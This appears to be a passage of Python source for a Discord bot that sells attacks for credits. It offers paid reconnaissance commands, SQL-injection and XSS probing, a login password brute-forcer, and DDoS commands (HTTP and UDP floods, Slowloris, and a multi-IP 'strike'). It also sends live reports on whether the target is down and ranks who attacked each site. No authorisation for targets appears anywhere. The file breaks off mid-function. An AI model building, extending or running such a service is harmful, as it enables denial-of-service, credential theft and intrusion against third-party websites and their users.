    async def balance(self, i, member: discord.Member | None = None):
        t = member or i.user
        row = self.bot.db.user(t.id)
        s = " · unlimited" if self.bot.economy.free(t.id) else ""
        await i.response.send_message(embed=emb(f"Balance — {t.display_name}",
            f"**{self.bot.economy.bal(t.id)}**{s}\ninvites `{row['invites'] if row else 0}`"),
            ephemeral=True)

    @app_commands.command(name="daily", description="Free credits, once a day")
    async def daily(self, i):
        if self.cfg.free:
            await i.response.send_message(embed=e_info("Not needed", "No credits on this server."),
                                          ephemeral=True)
            return
        self.bot.economy.ensure(i.user.id)
        row = self.bot.db.user(i.user.id)
        left = 86400 - (int(time.time()) - int(row["last_daily"]))
        if left > 0:
            await i.response.send_message(embed=e_warn("Already claimed",
                f"`{left // 3600}h {left % 3600 // 60}m`"), ephemeral=True)
            return
        r = int(self.cfg.get("economy", "daily_reward", default=25))
        self.bot.db.daily(i.user.id)
        self.bot.economy.grant(i.user.id, r)
        await i.response.send_message(embed=e_ok("Claimed", f"+**{r}** credits"))

    @app_commands.command(name="transfer", description="Give credits to someone")
    async def transfer(self, i, member: discord.Member, amount: app_commands.Range[int, 1, 100000]):
        if member.id == i.user.id or member.bot:
            await i.response.send_message(embed=e_err("Pick a real person"), ephemeral=True)
            return
        bal = self.bot.economy.bal(i.user.id)
        if bal < amount:
            raise NoCredits(amount, bal)
        got = self.bot.economy.transfer(i.user.id, member.id, amount)
        await i.response.send_message(embed=e_ok("Sent",
            f"{member.mention} got **{got}**" + (f" (tax {amount - got})" if amount != got else "")))

    @app_commands.command(name="invites", description="How many people you brought in")
    async def invites(self, i):
        row = self.bot.db.user(i.user.id)
        await i.response.send_message(embed=emb("Invites",
            f"**{row['invites'] if row else 0}** · {self.cfg.get('economy', 'invite_reward')} each"),
            ephemeral=True)

    @app_commands.command(name="leaderboard", description="Richest users")
    async def leaderboard(self, i):
        rows = self.bot.db.top(10)
        if not rows:
            await i.response.send_message(embed=e_info("Nobody has credits"), ephemeral=True)
            return
        await i.response.send_message(embed=emb("Leaderboard", "\n".join(
            f"`{n}.` <@{r['user_id']}> — **{r['credits']}**" for n, r in enumerate(rows, 1))))


class Recon(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    async def pay(self, i, key):
        cost = int(self.cfg.get("economy", key, default=10))
        self.bot.economy.charge(i.user.id, cost)
        return cost

    @app_commands.command(name="target", description="Everything about a site, plus who attacked it before")
    async def target(self, i, host: str):
        await i.response.defer()
        try:
            h, _ = parse_target(host)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = await self.pay(i, "target_cost")
        self.bot.db.log_recon(i.user.id, "target", h, cost)
        try:
            ips = await resolve(h)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("DNS failed", str(exc)))
            return
        data = await geo(self.bot.probe_session, ips)
        hist = self.bot.db.target_history(h)
        total = self.bot.db.target_total(h)
        e = emb(f"Target — {h}", f"`{cost}` credits")
        e.add_field(name="IPs", value="\n".join(f"`{x}`" for x in ips[:10]), inline=False)
        for d in data[:2]:
            if d.get("status") == "success":
                e.add_field(name=d.get("query", "?"), inline=False, value=(
                    f"{d.get('country', '?')} / {d.get('city', '?')}\n"
                    f"ISP `{d.get('isp', '?')}`\nAS `{d.get('as', '?')}`"))
        e.add_field(name="Times attacked", value=f"`{total['n'] or 0}`")
        e.add_field(name="Packets thrown", value=f"`{total['p'] or 0:,}`")
        if hist:
            e.add_field(name="Who attacked", inline=False, value="\n".join(
                f"<@{r['user_id']}> — {r['n']}x, {r['p']:,} packets, <t:{int(r['last'])}:R>"
                for r in hist[:8]))
        else:
            e.add_field(name="Who attacked", value="nobody yet", inline=False)
        await i.followup.send(embed=e)

    @app_commands.command(name="ip-check", description="Turn a domain into IPs and location")
    async def ip_check(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = await self.pay(i, "ipcheck_cost")
        self.bot.db.log_recon(i.user.id, "ip", host, cost)
        try:
            ips = await resolve(host)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Lookup failed", str(exc)))
            return
        data = await geo(self.bot.probe_session, ips)
        e = emb(f"IPs — {host}", f"{len(ips)} address(es) · `{cost}` credits")
        e.add_field(name="Addresses", value="\n".join(f"`{x}`" for x in ips[:20]), inline=False)
        for d in data[:4]:
            if d.get("status") != "success":
                continue
            e.add_field(name=d.get("query", "?"), inline=False, value=(
                f"{d.get('country', '?')} / {d.get('city', '?')}\nISP `{d.get('isp', '?')}`\n"
                f"AS `{d.get('as', '?')}`\nPTR `{d.get('reverse') or '—'}`"))
        await i.followup.send(embed=e)

    @app_commands.command(name="port-scan", description="Check which ports are open")
    async def port_scan(self, i, target: str):
        await i.response.defer()
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad target", str(exc)))
            return
        cost = await self.pay(i, "portscan_cost")
        self.bot.db.log_recon(i.user.id, "ports", host, cost)
        found = await scan(host, PORTS)
        e = (e_ok if found else e_warn)(f"Ports — {host}",
            ", ".join(f"`{p}`" for p in found) or "nothing answered")
        e.set_footer(text=f"{len(PORTS)} probed · {cost} credits")
        await i.followup.send(embed=e)

    @app_commands.command(name="headers", description="Read the server's HTTP headers")
    async def headers(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "headers_cost")
        self.bot.db.log_recon(i.user.id, "headers", url, cost)
        r = await grab_headers(url)
        if "error" in r:
            await i.followup.send(embed=e_err("Failed", r["error"]))
            return
        keep = {k: v for k, v in r["headers"].items() if k.lower() in {
            "server", "x-powered-by", "cf-ray", "via", "content-type", "location",
            "x-generator", "x-aspnet-version", "x-cache", "x-frame-options"}}
        e = emb(f"Headers — {r['url']}", f"status `{r['status']}`")
        e.add_field(name="Signature", inline=False,
                    value="\n".join(f"`{k}`: {v[:80]}" for k, v in list(keep.items())[:12]) or "none")
        await i.followup.send(embed=e)

    @app_commands.command(name="dns", description="DNS records for a domain")
    async def dns(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "dns_cost")
        self.bot.db.log_recon(i.user.id, "dns", host, cost)
        e = emb(f"DNS — {host}", f"`{cost}` credits")
        for rtype in ("A", "AAAA", "MX", "TXT", "NS", "CNAME"):
            try:
                async with self.bot.probe_session.get(
                        "https://cloudflare-dns.com/dns-query",
                        params={"name": host, "type": rtype},
                        headers={"accept": "application/dns-json"},
                        timeout=aiohttp.ClientTimeout(total=8)) as r:
                    d = await r.json(content_type=None)
                answers = [a.get("data") for a in d.get("Answer", []) or []]
            except Exception:
                answers = []
            if answers:
                e.add_field(name=rtype, value="\n".join(f"`{a[:80]}`" for a in answers[:6]), inline=False)
        if not e.fields:
            e.description = "No records answered."
        await i.followup.send(embed=e)

    @app_commands.command(name="whois", description="Registration data for a domain")
    async def whois(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "whois_cost")
        self.bot.db.log_recon(i.user.id, "whois", host, cost)
        try:
            async with self.bot.probe_session.get(f"https://rdap.org/domain/{host}",
                                                  timeout=aiohttp.ClientTimeout(total=15)) as r:
                if r.status != 200:
                    await i.followup.send(embed=e_warn("No WHOIS data", f"`{r.status}`"))
                    return
                d = await r.json(content_type=None)
        except Exception as exc:
            await i.followup.send(embed=e_err("Lookup failed", str(exc)))
            return
        e = emb(f"WHOIS — {host}", f"`{cost}` credits")
        for ev in d.get("events", []):
            if ev.get("eventAction") in ("registration", "expiration", "last changed"):
                e.add_field(name=ev["eventAction"], value=str(ev.get("eventDate", "?"))[:19])
        for ns in d.get("nameservers", [])[:4]:
            e.add_field(name="nameserver", value=f"`{ns.get('ldhName', '?')}`", inline=False)
        await i.followup.send(embed=e)

    @app_commands.command(name="subdomains", description="Find subdomains from certificate logs")
    async def subdomains(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "sub_cost")
        self.bot.db.log_recon(i.user.id, "subs", host, cost)
        found = set()
        try:
            async with self.bot.probe_session.get(f"https://crt.sh/?q=%25.{host}&output=json",
                                                  timeout=aiohttp.ClientTimeout(total=25)) as r:
                for row in await r.json(content_type=None):
                    for name in str(row.get("name_value", "")).splitlines():
                        name = name.strip().lower().lstrip("*.")
                        if name.endswith(host) and len(name) < 80:
                            found.add(name)
        except Exception as exc:
            await i.followup.send(embed=e_err("crt.sh failed", str(exc)))
            return
        if not found:
            await i.followup.send(embed=e_warn("No subdomains found"))
            return
        listing = sorted(found)
        e = emb(f"Subdomains — {host}", f"**{len(listing)}** found · `{cost}` credits")
        e.add_field(name="Results", value="\n".join(f"`{s}`" for s in listing[:40]), inline=False)
        await i.followup.send(embed=e)

    @app_commands.command(name="tech", description="Guess what the site is built with")
    async def tech(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "tech_cost")
        self.bot.db.log_recon(i.user.id, "tech", url, cost)
        full = as_url(url)
        hits = set()
        try:
            async with self.bot.probe_session.get(full, timeout=aiohttp.ClientTimeout(total=12)) as r:
                blob = " ".join(f"{k}: {v}" for k, v in r.headers.items()).lower()
                blob += " " + (await r.text(errors="ignore"))[:60000].lower()
            for name, sigs in TECH_SIGS.items():
                if any(s in blob for s in sigs):
                    hits.add(name)
        except Exception as exc:
            await i.followup.send(embed=e_err("Request failed", str(exc)))
            return
        await i.followup.send(embed=(emb(f"Tech — {full}",
            ", ".join(f"`{h}`" for h in sorted(hits))) if hits else e_warn("Tech", "nothing recognised")))

    @app_commands.command(name="dirs", description="Look for common hidden paths")
    async def dirs(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "dirs_cost")
        self.bot.db.log_recon(i.user.id, "dirs", url, cost)
        root = as_url(url).rstrip("/")
        hits = []
        sem = asyncio.Semaphore(12)

        async def one(p):
            async with sem:
                try:
                    async with self.bot.probe_session.get(f"{root}/{p}",
                                                          timeout=aiohttp.ClientTimeout(total=8),
                                                          allow_redirects=False) as r:
                        if r.status not in (404, 400):
                            hits.append((p, r.status))
                except Exception:
                    pass

        await asyncio.gather(*(one(p) for p in PATHS))
        if not hits:
            await i.followup.send(embed=e_warn("Directories", "nothing found"))
            return
        hits.sort(key=lambda x: x[1])
        e = emb(f"Paths — {root}", f"**{len(hits)}** hits · `{cost}` credits")
        e.add_field(name="Results", inline=False, value="\n".join(f"`{s}` /{p}" for p, s in hits[:35]))
        await i.followup.send(embed=e)

    @app_commands.command(name="ssl", description="Certificate details")
    async def ssl_cmd(self, i, domain: str):
        await i.response.defer()
        try:
            host, _ = parse_target(domain)
        except BadTarget as exc:
            await i.followup.send(embed=e_err("Bad domain", str(exc)))
            return
        cost = await self.pay(i, "ssl_cost")
        self.bot.db.log_recon(i.user.id, "ssl", host, cost)
        try:
            pem = await asyncio.wait_for(asyncio.to_thread(ssl.get_server_certificate, (host, 443)), 12)
            from cryptography import x509
            cert = x509.load_pem_x509_certificate(pem.encode())
            e = emb(f"Certificate — {host}", f"`{cost}` credits")
            e.add_field(name="Subject", value=f"`{cert.subject.rfc4514_string()[:180]}`", inline=False)
            e.add_field(name="Issuer", value=f"`{cert.issuer.rfc4514_string()[:180]}`", inline=False)
            e.add_field(name="Expires", value=f"<t:{int(cert.not_valid_after_utc.timestamp())}:R>")
            try:
                sans = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName)
                e.add_field(name="Covers", inline=False, value=", ".join(
                    f"`{n}`" for n in sans.value.get_values_for_type(x509.DNSName)[:15]))
            except Exception:
                pass
        except Exception as exc:
            await i.followup.send(embed=e_err("Could not read certificate", str(exc)))
            return
        await i.followup.send(embed=e)

    @app_commands.command(name="cors", description="Check for a loose CORS policy")
    async def cors(self, i, url: str):
        await i.response.defer()
        cost = await self.pay(i, "cors_cost")
        self.bot.db.log_recon(i.user.id, "cors", url, cost)
        full = as_url(url)
        try:
            async with self.bot.probe_session.get(full, timeout=aiohttp.ClientTimeout(total=12),
                                                  headers={"Origin": "https://evil.example"}) as r:
                allow = r.headers.get("access-control-allow-origin", "none")
                creds = r.headers.get("access-control-allow-credentials", "no")
        except Exception as exc:
            await i.followup.send(embed=e_err("Request failed", str(exc)))
            return
        loose = allow == "*" or "evil.example" in allow
        await i.followup.send(embed=(e_warn if loose else e_ok)(f"CORS — {full}",
            f"Allow-Origin `{allow}` · Credentials `{creds}`\n\n"
            + ("Loose, any site can read responses." if loose else "Tight.")))


class WebHack(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    async def pay(self, i, key):
        cost = int(self.cfg.get("economy", key, default=20))
        self.bot.economy.charge(i.user.id, cost)
        return cost

    @app_commands.command(name="sqli", description="Test a link for SQL injection")
    async def sqli(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "sqli_cost")
        self.bot.db.log_recon(i.user.id, "sqli", full, cost)
        try:
            async with self.bot.probe_session.get(full, timeout=aiohttp.ClientTimeout(total=12)) as r:
                base = (await r.text(errors="ignore"))[:40000].lower()
        except Exception as exc:
            await i.followup.send(embed=e_err("Unreachable", str(exc)))
            return
        findings = []
        for payload in SQL_PAYLOADS:
            try:
                async with self.bot.probe_session.get(inject(full, payload),
                                                      timeout=aiohttp.ClientTimeout(total=12)) as r:
                    body = (await r.text(errors="ignore"))[:40000].lower()
            except Exception:
                continue
            for sig in SQL_ERRORS:
                if sig in body and sig not in base:
                    findings.append((payload, f"error leaked `{sig}`"))
                    break
            else:
                if abs(len(body) - len(base)) > 200:
                    findings.append((payload, f"length shifted {abs(len(body) - len(base))}b"))
        if not findings:
            await i.followup.send(embed=e_warn("SQL injection", "no obvious holes"))
            return
        e = emb(f"SQLi — {full}", f"**{len(findings)}** signal(s) · `{cost}` credits")
        e.add_field(name="Signals", inline=False, value="\n".join(f"`{p}` → {w}" for p, w in findings[:8]))
        e.add_field(name="Meaning", inline=False, value="Page reacts to quotes. Likely injectable, not proven.")
        await i.followup.send(embed=e)

    @app_commands.command(name="xss", description="Test a link for cross-site scripting")
    async def xss(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "xss_cost")
        self.bot.db.log_recon(i.user.id, "xss", full, cost)
        findings = []
        for payload in XSS_PAYLOADS:
            try:
                async with self.bot.probe_session.get(inject(full, payload),
                                                      timeout=aiohttp.ClientTimeout(total=12)) as r:
                    body = await r.text(errors="ignore")
            except Exception:
                continue
            if payload in body:
                findings.append((payload, "reflected unescaped"))
            elif payload.replace('"', "&quot;") in body:
                findings.append((payload, "reflected, escaped"))
        if not findings:
            await i.followup.send(embed=e_warn("XSS", "payloads not reflected"))
            return
        e = emb(f"XSS — {full}", f"**{len(findings)}** reflection(s) · `{cost}` credits")
        e.add_field(name="Signals", inline=False, value="\n".join(f"`{p[:40]}` → {w}" for p, w in findings[:8]))
        await i.followup.send(embed=e)

    @app_commands.command(name="open-redirect", description="Test for an open redirect")
    async def open_redirect(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "openredir_cost")
        self.bot.db.log_recon(i.user.id, "openredir", full, cost)
        probe = inject(full, "https://example.com")
        try:
            async with self.bot.probe_session.get(probe, allow_redirects=True,
                                                  timeout=aiohttp.ClientTimeout(total=12)) as r:
                final = str(r.url)
                hop = r.history[0].headers.get("Location", "") if r.history else ""
        except Exception as exc:
            await i.followup.send(embed=e_err("Failed", str(exc)))
            return
        hit = "example.com" in final or "example.com" in hop
        await i.followup.send(embed=(e_warn if hit else e_ok)(f"Open redirect — {full}",
            f"Ended at `{final[:150]}`\n\n"
            + ("Followed our URL. Usable for phishing." if hit else "Stayed put.")))

    @app_commands.command(name="http-methods", description="Which HTTP verbs the server allows")
    async def http_methods(self, i, url: str):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "methods_cost")
        self.bot.db.log_recon(i.user.id, "methods", full, cost)
        try:
            async with self.bot.probe_session.options(full, timeout=aiohttp.ClientTimeout(total=10)) as r:
                allow = r.headers.get("allow", "not advertised")
                status = r.status
        except Exception as exc:
            await i.followup.send(embed=e_err("Failed", str(exc)))
            return
        risky = [m for m in ("PUT", "DELETE", "TRACE", "PATCH") if m in allow.upper()]
        await i.followup.send(embed=(e_warn if risky else e_ok)(f"Methods — {full}",
            f"OPTIONS returned `{status}`\nAllowed `{allow}`\n\n"
            + (f"Notable: {', '.join(risky)}" if risky else "Nothing unusual.")))

    @app_commands.command(name="brute", description="Guess a login password")
    async def brute(self, i, url: str, username: str | None = None, userlist: str | None = None,
                    wordlist: str | None = None, user_field: str = "username",
                    pass_field: str = "password"):
        await i.response.defer()
        full = as_url(url)
        cost = await self.pay(i, "brute_cost")
        self.bot.db.log_recon(i.user.id, "brute", full, cost)
        users = [u.strip() for u in userlist.split(",")] if userlist else [username or "admin"]
        passes = ([p.strip() for p in wordlist.split(",")] if wordlist else PASSWORDS)[:60]
        try:
            async with self.bot.probe_session.get(full, timeout=aiohttp.ClientTimeout(total=10)) as r:
                base = await r.text(errors="ignore")
                basic = r.status == 401
        except Exception as exc:
            await i.followup.send(embed=e_err("Unreachable", str(exc)))
            return
        fail_words = ("invalid", "incorrect", "wrong", "failed", "denied")
        hit = None
        tried = 0
        sem = asyncio.Semaphore(5)

        async def attempt(u, pw):
            nonlocal hit, tried
            if hit:
                return
            async with sem:
                if hit:
                    return
                tried += 1
                try:
                    if basic:
                        async with self.bot.probe_session.get(full, auth=aiohttp.BasicAuth(u, pw),
                                                              timeout=aiohttp.ClientTimeout(total=8)) as r:
                            if r.status == 200:
                                hit = (u, pw)
                    else:
                        async with self.bot.probe_session.post(
                                full, data={user_field: u, pass_field: pw},
                                timeout=aiohttp.ClientTimeout(total=10)) as r:
                            body = (await r.text(errors="ignore")).lower()
                            if len(body) != len(base) and not any(w in body for w in fail_words):
                                hit = (u, pw)
                except Exception:
                    pass

        for u in users[:6]:
            await asyncio.gather(*(attempt(u, pw) for pw in passes))
            if hit:
                break
        if hit:
            await i.followup.send(embed=e_ok("Password found", f"`{hit[0]}` : `{hit[1]}`\n`{full}`"))
        else:
            await i.followup.send(embed=e_warn("Nothing found",
                f"`{tried}` tries. Set `user_field`/`pass_field` or pass a `wordlist`."))


class Attack(commands.Cog):
    MODES = [app_commands.Choice(name="low — warm up", value="low"),
             app_commands.Choice(name="medium — normal", value="medium"),
             app_commands.Choice(name="high — strong", value="high"),
             app_commands.Choice(name="nuke — heavy", value="nuke"),
             app_commands.Choice(name="god — maximum", value="god")]
    METHOD = [app_commands.Choice(name="http — layer 7, chokes the page", value="http"),
              app_commands.Choice(name="udp — layer 4, floods the pipe", value="udp"),
              app_commands.Choice(name="both — both at once", value="both")]

    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    def _precheck(self, i):
        lim = self.cfg.get("limits", default={}) or {}
        if not self.cfg.is_owner(i.user.id):
            cd = int(lim.get("cooldown_seconds", 20))
            left = cd - (time.time() - self.bot.cd.get(i.user.id, 0))
            if left > 0:
                return f"Cooldown, `{left:.0f}s` left."
            mc = int(lim.get("max_concurrent_per_user", 2))
            if self.bot.db.active(i.user.id) >= mc:
                return f"Too many running, limit `{mc}`."
        return None

    def _workers(self, md):
        cap = int(self.cfg.get("engine", "max_workers", default=200))
        busy = self.bot.db.active_total()
        share = max(40, cap // max(1, busy + 1)) if busy > 1 else cap
        return max(5, min(int(md.get("workers", 50)), share))

    async def _pick_scheme(self, host, port):
        for scheme in ("https", "http"):
            url = f"{scheme}://{host}" + (f":{port}" if port and port not in (80, 443) else "")
            try:
                async with self.bot.probe_session.get(url, timeout=aiohttp.ClientTimeout(total=6),
                                                      allow_redirects=True) as r:
                    if r.status < 600:
                        return url
            except Exception:
                continue
        return f"http://{host}"

    @app_commands.command(name="ddos", description="Hit a target")
    @app_commands.choices(mode=MODES, method=METHOD)
    async def ddos(self, i, target: str, mode: app_commands.Choice[str],
                   method: app_commands.Choice[str] | None = None,
                   port: app_commands.Range[int, 1, 65535] | None = None):
        md = self.cfg.mode(mode.value)
        try:
            host, pport = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)), ephemeral=True)
            return
        if self.bot.db.bl_has(host):
            await i.response.send_message(embed=e_err("Blacklisted", f"`{host}`"), ephemeral=True)
            return
        why = self._precheck(i)
        if why:
            await i.response.send_message(embed=e_warn("Wait", why), ephemeral=True)
            return
        kind = method.value if method else "http"
        fport = port or pport or (443 if kind != "udp" else 80)
        cost = int(md.get("cost", 0))
        dur = min(int(md.get("duration", 60)), int(self.cfg.get("limits", "max_duration", default=900)))
        e = emb("Confirm attack", f"**{host}** port `{fport}`")
        e.add_field(name="Power", value=f"`{mode.value}` ({md.get('power')})")
        e.add_field(name="Method", value=f"`{kind}`")
        e.add_field(name="Duration", value=f"`{dur}s`")
        e.add_field(name="Workers", value=f"`{self._workers(md)}`")
        e.add_field(name="Price", value="free" if self.bot.economy.free(i.user.id) else f"`{cost}` credits")
        e.add_field(name="You get DMs", inline=False,
                    value="Live packet counts, successes, failures, target IP and whether the site is down.")
        payload = {"host": host, "port": fport, "method": kind, "mode": mode.value,
                   "cost": cost, "duration": dur, "multi": False}
        await i.response.send_message(embed=e, view=ConfirmView(self, i.user, payload))

    @app_commands.command(name="strike", description="Hit every IP of a target at once (double price)")
    @app_commands.choices(mode=MODES, method=METHOD)
    async def strike(self, i, target: str, mode: app_commands.Choice[str],
                     method: app_commands.Choice[str] | None = None):
        md = self.cfg.mode(mode.value)
        try:
            host, _ = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)), ephemeral=True)
            return
        why = self._precheck(i)
        if why:
            await i.response.send_message(embed=e_warn("Wait", why), ephemeral=True)
            return
        kind = method.value if method else "http"
        cost = int(md.get("cost", 0)) * int(self.cfg.get("economy", "strike_multiplier", default=2))
        dur = min(int(md.get("duration", 60)), int(self.cfg.get("limits", "max_duration", default=900)))
        e = emb("Confirm strike", f"Every IP behind **{host}** at once.")
        e.add_field(name="Power", value=f"`{mode.value}`")
        e.add_field(name="Price", value="free" if self.bot.economy.free(i.user.id) else f"`{cost}` credits")
        payload = {"host": host, "port": 443 if kind != "udp" else 80, "method": kind,
                   "mode": mode.value, "cost": cost, "duration": dur, "multi": True}
        await i.response.send_message(embed=e, view=ConfirmView(self, i.user, payload))

    @app_commands.command(name="slow", description="Slowloris: hold sockets open until the server chokes")
    @app_commands.choices(mode=MODES)
    async def slow(self, i, target: str, mode: app_commands.Choice[str],
                   port: app_commands.Range[int, 1, 65535] | None = None):
        md = self.cfg.mode(mode.value)
        try:
            host, pport = parse_target(target)
        except BadTarget as exc:
            await i.response.send_message(embed=e_err("Bad target", str(exc)), ephemeral=True)
            return
        why = self._precheck(i)
        if why:
            await i.response.send_message(embed=e_warn("Wait", why), ephemeral=True)
            return
        cost = int(md.get("cost", 0))
        dur = min(int(md.get("duration", 60)), int(self.cfg.get("limits", "max_duration", default=900)))
        conns = min(int(md.get("workers", 50)) * 3,
                    int(self.cfg.get("engine", "max_sockets", default=800)))
        e = emb("Confirm slowloris", f"**{host}** port `{pport or 80}`")
        e.add_field(name="Sockets held", value=f"`{conns}`")
        e.add_field(name="Duration", value=f"`{dur}s`")
        e.add_field(name="Price", value="free" if self.bot.economy.free(i.user.id) else f"`{cost}` credits")
        e.add_field(name="Why it works", inline=False,
                    value="Keeps hundreds of half-finished requests open so the server runs out of workers.")
        payload = {"host": host, "port": pport or 80, "method": "slow", "mode": mode.value,
                   "cost": cost, "duration": dur, "multi": False, "conns": conns}
        await i.response.send_message(embed=e, view=ConfirmView(self, i.user, payload))

    async def launch(self, i, p):
        self.bot.economy.charge(i.user.id, p["cost"])
        self.bot.cd[i.user.id] = time.time()
        md = self.cfg.mode(p["mode"]) or {}
        try:
            ips = await resolve(p["host"])
        except BadTarget as exc:
            self.bot.economy.refund(i.user.id, p["cost"])
            await i.followup.send(embed=e_err("DNS failed, refunded", str(exc)))
            return
        ips = ips if p["multi"] else ips[:1]
        url = await self._pick_scheme(p["host"], p["port"])
        aid = self.bot.db.attack(i.user.id, p["host"], ips[0], p["port"], p["method"],
                                 p["mode"], p["duration"], p["cost"])
        e = e_ok(f"Attack #{aid} running", f"**{p['host']}** → `{ips[0]}`")
        e.add_field(name="Method", value=f"`{p['method']}`")
        e.add_field(name="Mode", value=f"`{p['mode']}`")
        e.add_field(name="Ends in", value=f"`{p['duration']}s`")
        e.add_field(name="Feed", inline=False, value="Check your DMs.")
        await i.followup.send(embed=e)

        task = asyncio.create_task(self.run(aid, i.user, p, ips, md, e, url))
        self.bot.tasks_map[aid] = task
        task.add_done_callback(lambda _t, k=aid: self.bot.tasks_map.pop(k, None))

        ch = self.bot.get_channel(self.cfg.get("log_channel_id", default=0) or 0)
        if ch:
            try:
                await ch.send(embed=e_info(f"Attack #{aid}",
                    f"{i.user.mention} → `{p['host']}:{p['port']}` `{p['method']}` `{p['mode']}`"))
            except Exception:
                pass

    async def _probe(self, url):
        t0 = time.perf_counter()
        try:
            async with self.bot.probe_session.get(url, timeout=aiohttp.ClientTimeout(total=8),
                                                  allow_redirects=True) as r:
                await r.read(256)
                return True, r.status, (time.perf_counter() - t0) * 1000
        except Exception:
            return False, 0, (time.perf_counter() - t0) * 1000

    async def run(self, aid, user, p, ips, md, base_embed, url):
        eng = self.cfg.get("engine", default={}) or {}
        interval = int(eng.get("probe_interval", 15))
        pcount = int(eng.get("probe_count", 3))
        size = int(eng.get("udp_payload", 1024))
        workers = self._workers(md)
        pps = min(int(md.get("pps", 5000)), int(eng.get("max_pps", 40000)))
        stats = Stats()
        flood = asyncio.create_task(self._flood(p, ips, workers, pps, size, stats, url))
        okp = failp = 0
        down = 0
        lat = []
        try:
            while not flood.done():
                for _ in range(pcount):
                    good, status, ms = await self._probe(url)
                    lat.append(ms)
                    if good:
                        okp += 1
                    else:
                        failp += 1
                        down += interval / max(pcount, 1)
                if failp == 0:
                    state, col = "ONLINE, answering", OKC
                elif okp == 0:
                    state, col = "DOWN, no answer", BADC
                else:
                    state, col = "FLAPPING, unstable", WARNC
                avg = sum(lat[-6:]) / max(len(lat[-6:]), 1)
                rep = emb(f"Attack #{aid} — live", f"Target **{p['host']}**", col)
                rep.add_field(name="Status", value=f"**{state}**", inline=False)
                rep.add_field(name="Target IP", value=f"`{ips[0]}`", inline=False)
                rep.add_field(name="Packets sent", value=f"`{stats.sent:,}`")
                if p["method"] == "slow":
                    rep.add_field(name="Sockets held", value=f"`{p.get('conns', 0)}`")
                    rep.add_field(name="Alive", value=f"`{stats.delivered:,}`")
                else:
                    rep.add_field(name="Succeeded", value=f"`{stats.ok:,}`")
                    rep.add_field(name="Failed", value=f"`{stats.failed:,}`")
                rep.add_field(name="Rate", value=f"`{stats.rate():,}/s`")
                rep.add_field(name="Data pushed", value=f"`{stats.bytes / 1048576:.1f} MB`")
                rep.add_field(name="Probes ok/fail", value=f"`{okp}/{failp}`")
                rep.add_field(name="Avg latency", value=f"`{avg:.0f} ms`")
                rep.add_field(name="Seconds down", value=f"`{down:.0f}`")
                rep.add_field(name="Elapsed", value=f"`{stats.elapsed:.0f}s`")
                if stats.codes:
                    top = sorted(stats.codes.items(), key=lambda x: -x[1])[:3]
                    rep.add_field(name="HTTP codes", value=", ".join(f"`{c}`×{n}" for c, n in top))
                try:
                    await user.send(embed=rep)
                except Exception:
                    pass
                await asyncio.sleep(interval)
            await flood
        except asyncio.CancelledError:
            flood.cancel()
            self.bot.db.attack_done(aid, stats.sent, stats.failed, stats.bytes, "cancelled", "cancelled")
            raise

        if failp and okp == 0:
            verdict, col, note = "TARGET DOWN", BADC, "Site stopped answering completely."
        elif down > 0:
            verdict, col, note = "PARTIAL", WARNC, "Site dropped in and out."
        else:
            verdict, col, note = "SURVIVED", OKC, "Site never blinked."
        self.bot.db.attack_done(aid, stats.sent, stats.failed, stats.bytes, verdict, "finished")
        fin = emb(f"Attack #{aid} — {verdict}", note, col)
        fin.add_field(name="Target", value=f"`{p['host']}:{p['port']}`", inline=False)
        fin.add_field(name="Target IP", value=f"`{ips[0]}`", inline=False)
        fin.add_field(name="Packets sent", value=f"`{stats.sent:,}`")
        fin.add_field(name="Succeeded", value=f"`{stats.ok:,}`")
        fin.add_field(name="Failed", value=f"`{stats.failed:,}`")
        fin.add_field(name="Data pushed", value=f"`{stats.bytes / 1048576:.1f} MB`")
        fin.add_field(name="Seconds unreachable", value=f"`{down:.0f}`")
        try:
            await user.send(embed=fin)
        except Exception:
            pass
        try:
            base_embed.add_field(name="Result", value=f"**{verdict}**")
        except Exception:
            pass

    async def _flood(self, p, ips, workers, pps, size, stats, url):
        if p["method"] == "udp":
            await self.bot.engine.udp_flood(ips[0], p["port"], pps, p["duration"], stats, size)
        elif p["method"] == "slow":
            await self.bot.engine.slowloris(ips[0], p["port"], p.get("conns", 200),
                                            p["duration"], stats)
        elif p["method"] == "both":
            await asyncio.gather(
                self.bot.engine.http_flood(self.bot.flood_session, url, workers,
                                           p["duration"], stats, "GET"),
                self.bot.engine.udp_flood(ips[0], p["port"], pps // 2, p["duration"], stats, size))
        else:
            await self.bot.engine.http_flood(self.bot.flood_session, url, workers,
                                             p["duration"], stats, "GET")

    @app_commands.command(name="status", description="Your running attacks")
    async def status(self, i):
        rows = self.bot.db.all(
            "SELECT * FROM attacks WHERE user_id=? AND status='running' ORDER BY id DESC", (i.user.id,))
        if not rows:
